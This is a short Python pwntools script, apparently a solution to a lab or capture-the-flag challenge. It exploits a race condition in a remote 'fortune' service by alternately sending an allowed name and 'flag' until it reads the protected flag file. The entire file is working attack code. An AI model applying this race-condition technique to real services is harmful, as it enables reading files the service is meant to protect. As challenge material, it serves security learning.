from pwn import *

HOST = 'up.zoolab.org'
PORT = 10931

PASS_CHECK_FILE = b'fortune000'
TARGET_FILE = b'flag'

context.update(arch='amd64', os='linux', log_level='info')

conn = remote(HOST, PORT)
conn.recvuntil(b'.... or type a fortune name to read it.\n')

while True:
    conn.sendline(PASS_CHECK_FILE)
    conn.sendline(TARGET_FILE)
    output = conn.recvuntil(b'F> ')
    flag = conn.recvline().decode().strip()
    if "race" in flag:
        print(f"FLAG: {flag}")
        break

conn.close()